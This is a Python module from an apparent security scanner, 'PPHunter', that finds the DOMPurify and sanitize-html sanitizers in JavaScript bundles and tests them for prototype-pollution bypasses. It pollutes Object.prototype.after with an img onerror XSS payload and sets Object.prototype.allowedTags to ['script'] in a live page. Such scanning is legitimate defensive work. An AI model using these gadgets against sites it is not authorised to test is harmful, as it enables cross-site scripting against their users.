"""PPHunter — DOMPurify and sanitize-html PP bypass detection."""

from __future__ import annotations

import asyncio
from dataclasses import dataclass
from typing import Any


SANITIZER_PATTERNS = {
    "dompurify": [
        r'DOMPurify\s*=',
        r'DOMPurify\.version',
        r'DOMPurify\.sanitize',
        r'["\']dompurify["\']',
    ],
    "sanitize-html": [
        r'sanitizeHtml\s*\(',
        r'sanitize_html\s*\(',
        r'["\']sanitize-html["\']',
    ],
}


@dataclass
class SanitizerBypassResult:
    library: str
    version: str
    cve: str | None
    bypass_confirmed: bool
    bypass_method: str
    evidence: str


def detect_sanitizers(
    js_contents: dict[str, str],
) -> dict[str, dict]:
    """Detect sanitizer libraries in JS bundle contents."""
    detected: dict[str, dict] = {}

    for script_url, content in js_contents.items():
        for lib_name, patterns in SANITIZER_PATTERNS.items():
            for pattern in patterns:
                import re
                if re.search(pattern, content, re.IGNORECASE):
                    # Extract version if present — handle common JS patterns:
                    # DOMPurify.version = "1.2.3", DOMPurify["version"] = "1.2.3"
                    # { version: "1.2.3" } after dompurify detection
                    version_match = re.search(
                        rf'{lib_name}[^0-9]*v?([0-9]+\.[0-9]+\.[0-9]+)',
                        content, re.IGNORECASE
                    )
                    version = version_match.group(1) if version_match else "unknown"
                    if lib_name not in detected:
                        detected[lib_name] = {"version": version, "sources": []}
                    detected[lib_name]["sources"].append(script_url)
                    break

    return detected


async def check_dompurify_bypass(
    page: Any,
    version: str,
) -> SanitizerBypassResult:
    """
    Test for CVE-2024-45801 DOMPurify bypass via prototype pollution.

    The bypass: when SAFE_FOR_TEMPLATES is set, DOMPurify reads
    Node.prototype.after which can be polluted via PP.
    """
    try:
        # Inject the gadget: Object.prototype.after returns XSS payload
        xss_marker = f"pphunter_dompurify_{__import__('uuid').uuid4().hex[:8]}"
        bypass_payload = f"<img onerror=alert('{xss_marker}')>"

        await page.evaluate(
            f"""(val) => Object.prototype.after = function() {{ return val; }}""",
            bypass_payload,
        )

        # Run DOMPurify with SAFE_FOR_TEMPLATES
        result = await page.evaluate("""
            () => {
                if (typeof DOMPurify === 'undefined') return null;
                return DOMPurify.sanitize('<b>test</b>', {SAFE_FOR_TEMPLATES: true});
            }
        """)

        if result and xss_marker in result:
            # Verify DOMPurify version is vulnerable (≤ 3.0.8)
            major, minor, patch = _parse_version(version)
            cve = "CVE-2024-45801" if (major, minor, patch) <= (3, 0, 8) else None
            return SanitizerBypassResult(
                library="dompurify",
                version=version,
                cve=cve,
                bypass_confirmed=True,
                bypass_method="Node.prototype.after pollution (CVE-2024-45801)",
                evidence=f"DOMPurify.sanitize with SAFE_FOR_TEMPLATES returned: {result}",
            )
        else:
            return SanitizerBypassResult(
                library="dompurify",
                version=version,
                cve=None,
                bypass_confirmed=False,
                bypass_method="Node.prototype.after pollution",
                evidence=f"DOMPurify.sanitize result did not contain marker. Result: {result}",
            )
    except Exception as e:
        return SanitizerBypassResult(
            library="dompurify",
            version=version,
            cve=None,
            bypass_confirmed=False,
            bypass_method="Node.prototype.after pollution",
            evidence=f"Error during bypass test: {e}",
        )


async def test_sanitize_html_bypass(
    page: Any,
    version: str,
) -> SanitizerBypassResult:
    """Test for sanitize-html bypass via prototype pollution."""
    try:
        marker = f"pphunter_sanitize_{__import__('uuid').uuid4().hex[:8]}"
        # Try to inject allowedTags = ['script'] via prototype
        await page.evaluate(
            "() => Object.prototype.allowedTags = ['script']"
        )
        # This would require a server-side component to test properly
        # For client-side simulation, just report as detected
        return SanitizerBypassResult(
            library="sanitize-html",
            version=version,
            cve=None,
            bypass_confirmed=False,
            bypass_method="allowedTags prototype pollution",
            evidence="sanitize-html detected in bundle — full bypass requires server-side test",
        )
    except Exception as e:
        return SanitizerBypassResult(
            library="sanitize-html",
            version=version,
            cve=None,
            bypass_confirmed=False,
            bypass_method="allowedTags prototype pollution",
            evidence=f"Error during bypass test: {e}",
        )


async def check_sanitizer_bypass(
    page: Any,
    js_contents: dict[str, str],
) -> list[SanitizerBypassResult]:
    """Run sanitizer bypass detection on all detected sanitizers."""
    results: list[SanitizerBypassResult] = []
    sanitizers = detect_sanitizers(js_contents)

    for lib_name, info in sanitizers.items():
        version = info["version"]
        if lib_name == "dompurify":
            result = await check_dompurify_bypass(page, version)
            results.append(result)
        elif lib_name == "sanitize-html":
            result = await test_sanitize_html_bypass(page, version)
            results.append(result)

    return results


def _parse_version(version_str: str) -> tuple[int, int, int]:
    """Parse '1.2.3' into (1, 2, 3)."""
    try:
        parts = version_str.split(".")
        major = int(parts[0]) if len(parts) >= 1 else 0
        minor = int(parts[1]) if len(parts) >= 2 else 0
        patch = int(parts[2]) if len(parts) >= 3 else 0
        return (major, minor, patch)
    except (ValueError, IndexError):
        return (0, 0, 0)
